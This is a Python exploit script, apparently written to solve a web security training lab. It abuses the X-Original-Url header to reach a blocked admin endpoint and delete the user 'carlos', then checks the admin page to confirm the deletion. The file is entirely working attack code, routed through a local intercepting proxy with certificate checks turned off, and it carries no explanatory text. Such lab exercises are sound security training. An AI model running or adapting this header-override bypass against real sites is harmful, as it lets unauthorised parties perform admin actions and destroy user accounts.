import requests
import sys
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}
def access_control(s,url):
	headers={'X-Original-Url':'/admin/delete'}
	r=s.get(url+'/?username=carlos',headers=headers,verify=False,proxies=proxies)
	headers1={'X-Original-Url':'/admin'}
	response=s.get(url+'/',headers=headers1,verify=False,proxies=proxies)
	if "carlos" not in response.text:
		print("[+] Successfully deleted user Carlos")
	else:
		print("[-] Not successful exploit")
if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[+] Usage python3 {sys.argv} https://vulnserver.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	access_control(s,url)

